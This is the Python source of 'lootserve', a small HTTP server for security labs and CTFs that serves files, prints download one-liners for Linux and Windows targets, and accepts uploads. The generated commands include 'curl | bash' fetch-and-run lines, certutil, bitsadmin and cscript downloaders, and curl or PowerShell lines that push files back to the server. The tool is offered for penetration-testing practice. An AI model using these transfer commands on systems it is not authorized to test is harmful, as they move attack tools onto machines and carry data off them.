#!/usr/bin/env python3
"""
lootserve: a lightweight, single-file HTTP server for authorized security labs and CTFs.

Features:
- Static file serving
- Pre-generated wget/PowerShell one-liners
- Optional uploads via PUT/POST

Author: rzz0 (https://github.com/rzz0)
"""

import argparse
import email
import errno
import json
import os
import shlex
import shutil
import socket
import struct
import sys
import threading
import uuid
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from typing import Iterator, List, Optional, Tuple
from urllib.parse import parse_qs, urlparse
from urllib.parse import quote as url_quote
from urllib.parse import unquote as url_unquote

__version__ = "0.2.0"

DEFAULT_PORT_CANDIDATES = (80, 8000, 8080, 8888, 8181)
DEFAULT_UPLOAD_DIR = "uploads"
DEFAULT_MAX_UPLOAD_MB = 1024


# ---------- TTY / Colors ----------
def use_color(no_color: bool) -> bool:
    return (not no_color) and sys.stdout.isatty()


class Sty:
    def __init__(self, enabled: bool):
        self.enabled = enabled

    def c(self, code):
        return code if self.enabled else ""

    def icon(self, emoji: str) -> str:
        """Emoji prefix, dropped together with colors (--no-color / non-TTY)."""
        return f"{emoji} " if self.enabled else ""

    @property
    def B(self):
        return self.c("\033[1m")  # bold

    @property
    def D(self):
        return self.c("\033[0m")  # default/reset

    @property
    def CY(self):
        return self.c("\033[36m")  # cyan

    @property
    def GR(self):
        return self.c("\033[32m")  # green

    @property
    def YL(self):
        return self.c("\033[33m")  # yellow

    @property
    def MG(self):
        return self.c("\033[35m")  # magenta

    @property
    def BL(self):
        return self.c("\033[34m")  # blue


# ---------- IP helpers (tun0 by default) ----------
def _get_ip_by_iface_linux(iface: str) -> str:
    """Return the IPv4 address of a network interface (Linux only), or "" when unavailable."""
    SIOCGIFADDR = 0x8915
    try:
        import fcntl  # not available on Windows

        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            ifreq = struct.pack("256s", iface[:15].encode("utf-8"))
            res = fcntl.ioctl(s.fileno(), SIOCGIFADDR, ifreq)
        return socket.inet_ntoa(res[20:24])
    except Exception:
        return ""


def get_display_ip(host_arg: Optional[str], iface: str) -> str:
    if host_arg not in ("0.0.0.0", "", None):
        return host_arg
    ip = _get_ip_by_iface_linux(iface)
    if ip:
        return ip
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.connect(("8.8.8.8", 80))
            return s.getsockname()[0]
    except Exception:
        return "127.0.0.1"


# ---------- Paths ----------
def is_within(path: str, root: str) -> bool:
    """True when `path` is `root` or lives underneath it, with symlinks resolved."""
    try:
        path, root = os.path.realpath(path), os.path.realpath(root)
        return os.path.normcase(os.path.commonpath([path, root])) == os.path.normcase(root)
    except (ValueError, OSError):
        return False


# ---------- Uploads ----------
class UploadError(Exception):
    """An upload that must be answered with an HTTP error."""

    def __init__(self, code: int, message: str):
        super().__init__(message)
        self.code = code
        self.message = message


_LINE_MAX = 64 * 1024


class MultipartReader:
    """Minimal streaming multipart/form-data reader.

    Replaces the stdlib `cgi` module (removed in Python 3.13) without adding a
    dependency. File contents are streamed, never held in memory as a whole.
    """

    def __init__(self, fp, boundary: bytes, length: int):
        self._fp = fp
        self._left = length
        self._delim = b"--" + boundary
        self._last = self._delim + b"--"
        self._final = False

    def _readline(self) -> bytes:
        line = self._fp.readline(min(_LINE_MAX, self._left)) if self._left > 0 else b""
        if not line:
            raise UploadError(400, "Malformed multipart: unexpected end of body.")
        self._left -= len(line)
        return line

    def _is_delimiter(self, line: bytes) -> bool:
        stripped = line.rstrip(b" \t\r\n")
        if stripped == self._last:
            self._final = True
            return True
        return stripped == self._delim

    def _headers(self):
        raw = []
        while True:
            line = self._readline()
            if line in (b"\r\n", b"\n"):
                break
            raw.append(line)
            if len(raw) > 32:
                raise UploadError(400, "Malformed multipart: too many part headers.")
        return email.message_from_string(b"".join(raw).decode("utf-8", "replace"))

    def _body(self) -> Iterator[bytes]:
        # The line ending before a delimiter belongs to the delimiter, so each
        # line ending is held back until the next line proves it is content.
        held = b""
        line_start = True
        while True:
            line = self._readline()
            if line_start and self._is_delimiter(line):
                return
            if held == b"\r" and line == b"\n":  # CRLF split across two reads
                held, line_start = b"\r\n", True
                continue
            if line.endswith(b"\r\n"):
                data, end = line[:-2], b"\r\n"
            elif line.endswith(b"\n"):
                data, end = line[:-1], b"\n"
            elif line.endswith(b"\r"):
                data, end = line[:-1], b"\r"
            else:
                data, end = line, b""
            if held or data:
                yield held + data
            held = end
            line_start = end.endswith(b"\n")

    def files(self) -> Iterator[Tuple[Optional[str], str, Iterator[bytes]]]:
        """Yield (field name, filename, content chunks) for every file part."""
        while not self._is_delimiter(self._readline()):
            pass  # preamble
        while not self._final:
            headers = self._headers()
            body = self._body()
            filename = headers.get_filename()
            if filename:
                field = headers.get_param("name", header="content-disposition")
                yield (field if isinstance(field, str) else None), filename, body
            for _ in body:
                pass  # skip non-file fields and anything the caller left unread


UPLOAD_FORM = (
    "<!doctype html><html><head><meta charset='utf-8'><title>Upload</title>"
    "<style>body{font-family:system-ui,Segoe UI,Roboto,Arial;padding:2rem}"
    "form{border:1px solid #ddd;padding:1rem;border-radius:8px;max-width:480px}"
    "</style></head><body>"
    "<h2>File Upload</h2>"
    "<form method='POST' action='/upload' enctype='multipart/form-data'>"
    "<input type='file' name='file' required>"
    "<button type='submit'>Upload</button>"
    "</form>"
    "</body></html>"
)

# Control characters are escaped before a request line reaches the terminal or the log file.
_LOG_ESCAPES = {c: f"\\x{c:02x}" for c in (*range(0x20), *range(0x7F, 0xA0))}
_LOG_ESCAPES[ord("\\")] = "\\\\"


# ---------- HTTP handler with optional logging & uploads ----------
def make_handler(
    verbose: bool,
    logfile: Optional[str],
    upload_enabled: bool = False,
    upload_dir: Optional[str] = None,
    max_upload_mb: Optional[int] = DEFAULT_MAX_UPLOAD_MB,
    directory: Optional[str] = None,
    overwrite: bool = False,
):
    """Build the request handler class.

    Relative paths are resolved once, here, so the process working directory is
    never changed. `max_upload_mb` of None or 0 means no limit.
    """
    serve_root = os.path.realpath(directory or os.getcwd())
    upload_root = os.path.realpath(upload_dir or DEFAULT_UPLOAD_DIR)
    max_bytes = max_upload_mb * 1024 * 1024 if max_upload_mb and max_upload_mb > 0 else None
    # Uploads are write-only over HTTP unless the operator points them at the served directory.
    uploads_private = upload_enabled and upload_root != serve_root
    commit_lock = threading.Lock()

    class Handler(SimpleHTTPRequestHandler):
        server_version = f"lootserve/{__version__}"

        def version_string(self):
            return self.server_version  # no Python version in the Server header

        def __init__(self, *args, **kwargs):
            super().__init__(*args, directory=serve_root, **kwargs)

        def log_message(self, format, *args):
            if not verbose and not logfile:
                return
            msg = "%s - - [%s] %s\n" % (
                self.client_address[0],
                self.log_date_time_string(),
                (format % args).translate(_LOG_ESCAPES),
            )
            to_stdout = verbose
            if logfile:
                try:
                    with open(logfile, "a", encoding="utf-8") as f:
                        f.write(msg)
                except OSError:
                    to_stdout = True
            if to_stdout:
                sys.stdout.write(msg)

        # ----- responses -----
        def _write_response(self, code: int, body: str, content_type: str = "text/plain; charset=utf-8"):
            data = body.encode("utf-8")
            self.send_response(code)
            self.send_header("Content-Type", content_type)
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def _json(self, code: int, payload: dict):
            self._write_response(code, json.dumps(payload), content_type="application/json; charset=utf-8")

        def _json_error(self, code: int, message: str):
            self._json(code, {"status": "error", "message": message})

        # ----- upload helpers -----
        def _uploads_on(self) -> bool:
            if not upload_enabled:
                self._json_error(405, "Uploads are disabled. Start with --upload to enable.")
            return upload_enabled

        def _resolve_target(self, rel: str) -> str:
            """Map a client-supplied path into the upload directory, refusing anything that escapes it."""
            try:
                target = os.path.realpath(os.path.join(upload_root, rel)) if "\x00" not in rel else ""
            except (ValueError, OSError):
                target = ""
            if not target or target == upload_root or not is_within(target, upload_root):
                raise UploadError(403, "Forbidden path.")
            return target

        def _declared_length(self) -> int:
            raw = self.headers.get("Content-Length")
            if raw is None:
                raise UploadError(411, "Content-Length required.")
            try:
                length = int(raw)
            except ValueError:
                length = -1
            if length < 0:
                raise UploadError(400, "Invalid Content-Length.")
            if max_bytes is not None and length > max_bytes:
                raise UploadError(413, f"Payload too large (> {max_upload_mb} MB).")
            return length

        def _read_exact(self, length: int, chunk: int = 1024 * 1024) -> Iterator[bytes]:
            remaining = length
            while remaining > 0:
                data = self.rfile.read(min(chunk, remaining))
                if not data:
                    break
                remaining -= len(data)
                yield data

        def _commit(self, tmp: str, target: str) -> str:
            """Move a finished temp file into place and return its final path."""
            with commit_lock:
                final = target
                if not overwrite:
                    stem, ext = os.path.splitext(target)
                    n = 0
                    while os.path.lexists(final):
                        n += 1
                        final = f"{stem}.{n}{ext}"
                os.replace(tmp, final)
            return final

        def _store(self, target: str, chunks: Iterator[bytes], expected: Optional[int] = None) -> Tuple[str, int]:
            """Write `chunks` to a temp file next to `target`, then commit it. Returns (final path, size)."""
            tmp = f"{target}.part.{uuid.uuid4().hex}"
            received = 0
            try:
                os.makedirs(os.path.dirname(target), exist_ok=True)
                with open(tmp, "wb") as f:
                    for chunk in chunks:
                        f.write(chunk)
                        received += len(chunk)
                if expected is not None and received != expected:
                    raise UploadError(400, "Incomplete body received.")
                return self._commit(tmp, target), received
            except OSError as exc:
                raise UploadError(500, f"Write error: {exc.strerror or exc}") from exc
            finally:
                try:
                    if os.path.exists(tmp):
                        os.remove(tmp)
                except OSError:
                    pass

        def _receive_raw(self, rel: str, method: str):
            """Save the request body as `rel` (PUT, or POST with an explicit filename)."""
            try:
                target = self._resolve_target(rel)
                length = self._declared_length()
                final, size = self._store(target, self._read_exact(length), expected=length)
            except UploadError as exc:
                self._json_error(exc.code, exc.message)
                return
            out = {"status": "ok", "method": method, "saved": os.path.relpath(final, upload_root), "size": size}
            if method == "PUT":
                out["path"] = "/" + rel
            self._json(201, out)

        def _receive_multipart(self):
            boundary = self.headers.get_boundary()
            if self.headers.get_content_type() != "multipart/form-data" or not boundary:
                self._json_error(400, "Expected multipart/form-data at /upload.")
                return
            saved = []
            try:
                reader = MultipartReader(self.rfile, boundary.encode("utf-8", "replace"), self._declared_length())
                for field, filename, chunks in reader.files():
                    # Only the base name is kept: browsers and curl never send directories.
                    name = os.path.basename(filename.replace("\\", "/"))
                    final, size = self._store(self._resolve_target(name), chunks)
                    saved.append(
                        {
                            "field": field,
                            "filename": name,
                            "bytes": size,
                            "saved": os.path.relpath(final, upload_root),
                        }
                    )
            except UploadError as exc:
                self._json_error(exc.code, exc.message)
                return
            self._json(200, {"status": "ok", "method": "POST", "saved": saved, "count": len(saved)})

        # ----- HTTP methods -----
        def send_head(self):
            if uploads_private and is_within(self.translate_path(self.path), upload_root):
                self.send_error(404, "File not found")
                return None
            return super().send_head()

        def do_GET(self):
            if upload_enabled and urlparse(self.path).path.rstrip("/") == "/upload":
                self._write_response(200, UPLOAD_FORM, content_type="text/html; charset=utf-8")
                return
            super().do_GET()

        def do_PUT(self):
            if not self._uploads_on():
                return
            # The target file path is the request URL path
            rel = url_unquote(urlparse(self.path).path.lstrip("/"))
            if not rel or rel.endswith("/"):
                self._json_error(400, "Invalid target path for PUT.")
                return
            self._receive_raw(rel, "PUT")

        def do_POST(self):
            if not self._uploads_on():
                return
            parsed = urlparse(self.path)
            if parsed.path.rstrip("/") == "/upload":
                self._receive_multipart()
                return
            # Any other path: raw body, filename via X-Filename header or ?filename=
            header_name = self.headers.get("X-Filename")
            filename = url_unquote(header_name) if header_name else parse_qs(parsed.query).get("filename", [None])[0]
            if not filename:
                self._json_error(400, "Missing filename (use X-Filename header or ?filename=)")
                return
            self._receive_raw(filename, "POST")

    return Handler


class ReusableThreadingHTTPServer(ThreadingHTTPServer):
    allow_reuse_address = True


def start_server_with_port_selection(host: str, requested_port: Optional[int], handler_cls, sty: Sty):
    """Bind the HTTP server, falling back to preferred ports when needed."""
    tried = set()
    candidates = []
    if requested_port is not None:
        candidates.append(requested_port)
    for port in DEFAULT_PORT_CANDIDATES:
        if port not in candidates:
            candidates.append(port)

    for port in candidates:
        if port in tried:
            continue
        tried.add(port)
        try:
            server = ReusableThreadingHTTPServer((host, port), handler_cls)
        except OSError as exc:
            if exc.errno == errno.EADDRINUSE:
                print(f"{sty.YL}{sty.icon('⚠️ ')}Port {port} is already in use. Trying next…{sty.D}")
                continue
            if exc.errno == errno.EACCES:
                print(f"{sty.YL}{sty.icon('⚠️ ')}Permission denied on port {port}. Trying next…{sty.D}")
                continue
            raise
        actual_port = server.server_address[1]
        if requested_port is not None and requested_port not in (0, actual_port):
            print(f"{sty.YL}{sty.icon('ℹ️ ')}Using alternative port {actual_port}.{sty.D}")
        return server, actual_port

    server = ReusableThreadingHTTPServer((host, 0), handler_cls)
    actual_port = server.server_address[1]
    print(f"{sty.YL}{sty.icon('⚠️ ')}All preferred ports are busy. Using dynamic port {actual_port}.{sty.D}")
    return server, actual_port


# ---------- Utils ----------
def human_size(bytes_: int) -> str:
    for unit in ["B", "KB", "MB", "GB", "TB"]:
        if bytes_ < 1024.0:
            return f"{bytes_:,.0f} {unit}".replace(",", ".")
        bytes_ /= 1024.0
    return f"{bytes_:,.0f} PB".replace(",", ".")


def list_regular_files(directory: str, recursive: bool = False, exclude: Optional[str] = None) -> List[Tuple[str, int]]:
    """List (relative path, size) for the files to advertise. `exclude` is a directory to skip."""
    out = []
    if recursive:
        for root, dirs, files in os.walk(directory):
            dirs[:] = sorted(d for d in dirs if not exclude or not is_within(os.path.join(root, d), exclude))
            files.sort()
            for name in files:
                path = os.path.join(root, name)
                if not os.path.isfile(path):
                    continue
                try:
                    sz = os.path.getsize(path)
                except OSError:
                    sz = 0
                rel_path = os.path.relpath(path, directory)
                out.append((rel_path, sz))
    else:
        for name in sorted(os.listdir(directory)):
            path = os.path.join(directory, name)
            if os.path.isfile(path):
                try:
                    sz = os.path.getsize(path)
                except OSError:
                    sz = 0
                out.append((name, sz))
    return out


# ---------- Snippets ----------


def cmd_quote(arg: str) -> str:
    """Quote a string for cmd.exe command arguments."""
    return '"' + arg.replace('"', '""') + '"'


def ps_literal(arg: str) -> str:
    """Return a single-quoted PowerShell literal."""
    return "'" + arg.replace("'", "''") + "'"


def single_quote_literal(arg: str) -> str:
    """Escape a string for inclusion in a single-quoted literal."""
    return arg.replace("\\", "\\\\").replace("'", "\\'")


def win_cmds(url: str, filename: str):
    """Windows HTTP download methods (no SMB/FTP/TFTP),
    ordered from convenient to legacy-compatible."""
    cmds = []
    # Preferred
    ps_url = ps_literal(url)
    ps_filename = ps_literal(filename)
    cmd_url = cmd_quote(url)
    cmd_filename = cmd_quote(filename)

    cmds.append(f'powershell -Command "iwr -UseBasicParsing {ps_url} -OutFile {ps_filename}"')
    cmds.append(
        'powershell -Command "[System.Net.ServicePointManager]::SecurityProtocol='
        "[System.Net.SecurityProtocolType]::Tls12; "
        f'(New-Object Net.WebClient).DownloadFile({ps_url},{ps_filename})"'
    )
    cmds.append(f"curl.exe -L -o {cmd_filename} {cmd_url}")
    # Classic/legacy
    cmds.append(f"certutil -urlcache -split -f {cmd_url} {cmd_filename}")
    cmds.append("bitsadmin /transfer dl /priority foreground " + cmd_url + " " + cmd_quote("%CD%\\" + filename))
    cmds.append(f'powershell -Command "Start-BitsTransfer -Source {ps_url} -Destination {ps_filename}"')
    # Resilient using .NET HttpClient
    cmds.append(
        f'powershell -Command "$u={ps_url};$p={ps_filename};'
        "Add-Type -AssemblyName System.Net.Http;"
        "$h=[System.Net.Http.HttpClient]::new();"
        "[System.Net.ServicePointManager]::SecurityProtocol=[System.Net.SecurityProtocolType]::Tls12;"
        '[IO.File]::WriteAllBytes($p, ($h.GetByteArrayAsync($u).GetAwaiter().GetResult()))"'
    )
    # Very legacy: COM + ADODB (HTTP)
    js_url = single_quote_literal(url)
    js_filename = single_quote_literal(filename)
    cmds.append(
        "cmd /c \"echo var x=new ActiveXObject('MSXML2.XMLHTTP');"
        f"x.open('GET','{js_url}',false);x.send();"
        "var s=new ActiveXObject('ADODB.Stream');s.Type=1;s.Open();"
        "s.Write(x.responseBody);s.SaveToFile('" + js_filename + "',2);\" > dl.js && cscript //nologo dl.js"
    )
    return cmds


def linux_cmds(url: str, filename: str):
    """Linux HTTP download methods (no SMB/FTP/TFTP/SSH),
    ordered from standard tools to accelerators and language one-liners."""
    cmds = []
    filename_arg = shlex.quote(filename)
    url_arg = shlex.quote(url)
    single_quoted_url = single_quote_literal(url)
    single_quoted_filename = single_quote_literal(filename)
    # Preferred
    cmds.append(f"wget -O {filename_arg} {url_arg}")
    cmds.append(f"curl -o {filename_arg} {url_arg}")
    if filename.lower().endswith(".sh"):
        cmds.append(f"curl -fsSL {url_arg} | bash")
    # Accelerators
    cmds.append(f"aria2c -x16 -s16 -o {filename_arg} {url_arg}")
    cmds.append(f"axel -n 10 -o {filename_arg} {url_arg}")
    # Language one-liners
    cmds.append(
        f"python3 -c \"import urllib.request as u; u.urlretrieve('{single_quoted_url}','{single_quoted_filename}')\""
    )
    cmds.append(f"perl -MLWP::Simple -e \"getstore('{single_quoted_url}','{single_quoted_filename}')\"")
    # Post-download
    cmds.append(f"chmod +x {filename_arg}")
    return cmds


def one_liner(client: str, url: str, filename: str, silent: bool = False) -> str:
    """Return a compact, preferred download command for the given client OS."""
    if client == "windows":
        if silent:
            return f'powershell -c "(New-Object Net.WebClient).DownloadFile({ps_literal(url)},{ps_literal(filename)})"'
        return f'powershell -Command "iwr -UseBasicParsing {ps_literal(url)} -OutFile {ps_literal(filename)}"'
    elif client == "linux":
        if silent:
            return f"wget -q -O {shlex.quote(filename)} {shlex.quote(url)}"
        return f"wget -O {shlex.quote(filename)} {shlex.quote(url)}"
    else:
        raise ValueError(f"Unsupported client: {client}")


# ---------- Pretty printing ----------
def print_header(sty: Sty, title: str):
    width = shutil.get_terminal_size((100, 20)).columns
    bar = "─" * max(10, min(width - 2, 78))
    print(f"{sty.CY}{bar}{sty.D}\n{sty.B}{title}{sty.D}\n{sty.CY}{bar}{sty.D}")


def print_file_block_compact_dual(
    sty: Sty, url: str, display_name: str, size: int, download_name: str, silent: bool = False
):
    """Compact output: one-liners for Linux and Windows."""
    size_txt = human_size(size)
    print(f"{sty.B}•{sty.D} {display_name} {sty.MG}[{size_txt}]{sty.D}")
    # Linux (wget)
    print(f"  {sty.BL}Linux:{sty.D}   {one_liner('linux', url, download_name, silent)}")
    # Windows (iwr)
    print(f"  {sty.BL}Windows:{sty.D} {one_liner('windows', url, download_name, silent)}")


def print_file_block(
    sty: Sty,
    url: str,
    display_name: str,
    size: int,
    client: str,
    compact: bool,
    download_name: str,
    silent: bool = False,
):
    size_txt = human_size(size)
    if compact:
        print(f"{sty.B}•{sty.D} {display_name} {sty.MG}[{size_txt}]{sty.D}")
        print(f"  {one_liner(client, url, download_name, silent)}")
        return

    # Full block with URL + multiple methods
    print(f"{sty.B}{sty.icon('📄')}{display_name}{sty.D} {sty.MG}[{size_txt}]{sty.D}")
    print(f"{sty.GR}URL:{sty.D} {url}")
    if client == "windows":
        print(f"{sty.BL}Windows (CMD/PowerShell):{sty.D}")
        for c in win_cmds(url, download_name):
            print(f"  {c}")
    else:
        print(f"{sty.BL}Linux:{sty.D}")
        for c in linux_cmds(url, download_name):
            print(f"  {c}")
    print()


def print_listing(
    sty: Sty,
    base_ip: str,
    port: int,
    directory: str,
    client: Optional[str],
    full: bool,
    recursive: bool,
    silent: bool = False,
    exclude: Optional[str] = None,
):
    files = list_regular_files(directory, recursive=recursive, exclude=exclude)
    if not files:
        print(f"{sty.YL}{sty.icon('⚠️ ')}No files in the served directory.{sty.D}")
        return

    # Title
    mode = "full" if full else "compact"
    if client:
        title = f"Available files ({mode}) · commands for {client}"
    else:
        title = f"Available files ({mode}) · Linux & Windows {'commands' if full else 'one-liners'}"
    print_header(sty, title)

    for name, size in files:
        url_path = "/".join(url_quote(part) for part in name.split(os.sep))
        url = f"http://{base_ip}:{port}/{url_path}"
        display_name = name
        download_name = os.path.basename(name)
        if client:
            # Single client chosen
            print_file_block(
                sty, url, display_name, size, client, compact=not full, download_name=download_name, silent=silent
            )
        elif full:
            # Full blocks for both OS
            print(f"{sty.B}{sty.icon('📄')}{display_name}{sty.D} {sty.MG}[{human_size(size)}]{sty.D}")
            print(f"{sty.GR}URL:{sty.D} {url}")
            print(f"{sty.BL}Linux:{sty.D}")
            for c in linux_cmds(url, download_name):
                print(f"  {c}")
            print(f"{sty.BL}Windows:{sty.D}")
            for c in win_cmds(url, download_name):
                print(f"  {c}")
            print()
        else:
            # Compact (default) for both Linux & Windows
            print_file_block_compact_dual(sty, url, display_name, size, download_name, silent=silent)


# ---------- Main ----------
def main():
    parser = argparse.ArgumentParser(
        description="lootserve: a lightweight, single-file HTTP server for authorized security labs and CTFs."
    )
    parser.add_argument("-V", "--version", action="version", version=f"%(prog)s {__version__}")
    parser.add_argument("-p", "--port", type=int, help="Port to listen on (optional; tries 80,8000,8080,8888,8181).")
    parser.add_argument(
        "-H",
        "--host",
        default=None,
        help="Bind address (default: the --iface address when that interface exists, otherwise 0.0.0.0).",
    )
    parser.add_argument("-d", "--dir", default=".", help="Directory to serve (default: current dir).")
    parser.add_argument(
        "-r", "--recursive", action="store_true", help="Include files from subdirectories in the printed listing."
    )
    parser.add_argument(
        "--iface", default="tun0", help="Interface to bind to and to use in printed URLs (default: tun0)."
    )
    parser.add_argument("-v", "--verbose", action="store_true", help="Show access logs (GET/200, etc.).")
    parser.add_argument("--logfile", default=None, help="Write access logs to a file (optional).")
    parser.add_argument(
        "--client",
        choices=["linux", "windows"],
        help="Restrict commands to the specified OS. Without this, show Linux and Windows.",
    )
    parser.add_argument("--full", action="store_true", help="Show detailed mode (all methods). Default is compact.")
    parser.add_argument("--no-color", action="store_true", help="Disable colored output and emojis.")
    parser.add_argument("--upload", action="store_true", help="Enable file uploads via PUT/POST.")
    parser.add_argument(
        "--upload-dir",
        default=None,
        help=f"Directory to save uploads (default: ./{DEFAULT_UPLOAD_DIR}). It is never served back.",
    )
    parser.add_argument(
        "--max-upload-mb",
        type=int,
        default=DEFAULT_MAX_UPLOAD_MB,
        help=f"Max upload size in MB (default: {DEFAULT_MAX_UPLOAD_MB}; 0 disables the limit).",
    )
    parser.add_argument(
        "--overwrite",
        action="store_true",
        help="Let uploads replace existing files (default: keep both, renaming the new one).",
    )
    parser.add_argument(
        "-s", "--silent", action="store_true", help="Generate download commands with no output (silent mode)."
    )
    args = parser.parse_args()

    # Never crash on a console that cannot encode emojis or box characters, and
    # flush every line so output shows up at once when piped (e.g. `| tee`)
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(errors="replace", line_buffering=True)
        except (AttributeError, ValueError, OSError):
            pass

    sty = Sty(use_color(args.no_color))

    if not os.path.isdir(args.dir):
        print(f"Error: directory does not exist: {args.dir}", file=sys.stderr)
        sys.exit(1)

    # Every path is resolved against the directory lootserve was launched from
    serve_dir = os.path.realpath(args.dir)
    upload_dir = os.path.realpath(args.upload_dir or DEFAULT_UPLOAD_DIR)
    logfile = os.path.abspath(args.logfile) if args.logfile else None
    max_upload_mb = args.max_upload_mb if args.max_upload_mb > 0 else None

    iface_ip = "" if args.host else _get_ip_by_iface_linux(args.iface)
    bind_host = args.host or iface_ip or "0.0.0.0"
    display_ip = get_display_ip(bind_host, args.iface)

    Handler = make_handler(
        args.verbose,
        logfile,
        upload_enabled=args.upload,
        upload_dir=upload_dir,
        max_upload_mb=max_upload_mb,
        directory=serve_dir,
        overwrite=args.overwrite,
    )
    try:
        httpd, port = start_server_with_port_selection(bind_host, args.port, Handler, sty)
    except OSError as e:
        print(f"Error starting server: {e}", file=sys.stderr)
        sys.exit(2)

    uploads_private = args.upload and upload_dir != serve_dir
    print_listing(
        sty,
        display_ip,
        port,
        serve_dir,
        args.client,
        args.full,
        args.recursive,
        args.silent,
        exclude=upload_dir if uploads_private else None,
    )

    warn = f"{sty.YL}{sty.icon('⚠️ ')}"
    print_header(sty, "Server")
    print(f"{sty.icon('📡')}{sty.B}URL:{sty.D} http://{display_ip}:{port}/  {sty.YL}(CTRL+C to quit){sty.D}")
    print(f"{sty.icon('📁')}{sty.B}Directory:{sty.D} {serve_dir}")
    if iface_ip:
        bind_note = f" ({args.iface})"
    else:
        bind_note = " (all interfaces)" if bind_host == "0.0.0.0" else ""
    print(f"{sty.icon('🔌')}{sty.B}Bind:{sty.D} {bind_host}{bind_note}")
    if not args.host and not iface_ip:
        print(f"{warn}Interface {args.iface} not found: listening on all interfaces. Use --iface or -H.{sty.D}")
    if args.upload:
        lim = f"limit: {max_upload_mb} MB" if max_upload_mb else "no size limit"
        policy = "existing files are overwritten" if args.overwrite else "existing files are kept"
        print(f"{sty.icon('⬆️ ')}{sty.B}Uploads:{sty.D} ENABLED → {upload_dir} · {lim} · {policy}")
        example_url = f"http://{display_ip}:{port}/file"
        ps_url = ps_literal(example_url)
        ps_file = ps_literal(".\\file")
        print(
            f"   PUT:   Invoke-WebRequest -Uri {ps_url} -Method Put -InFile {ps_file}"
            ' -ContentType "application/octet-stream"'
        )
        print(f"   PUT:   curl -T file {example_url}")
        print(f"   POST:  curl -F file=@file http://{display_ip}:{port}/upload")
        print(f"   POST*: curl --data-binary @file -H 'X-Filename: file' http://{display_ip}:{port}/raw")
        if not uploads_private:
            print(
                f"{warn}Uploads land in the served directory: anyone who reaches this server can download them.{sty.D}"
            )
    if args.verbose:
        xtra = f" and {logfile}" if logfile else ""
        print(f"{sty.icon('📝')}Access log: ON (stdout{xtra})")
    elif logfile:
        print(f"{sty.icon('📝')}Access log → {logfile}")
    if logfile and is_within(logfile, serve_dir):
        print(f"{warn}The log file is inside the served directory and can be downloaded.{sty.D}")

    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\nShutting down…")
    finally:
        httpd.server_close()


if __name__ == "__main__":
    main()
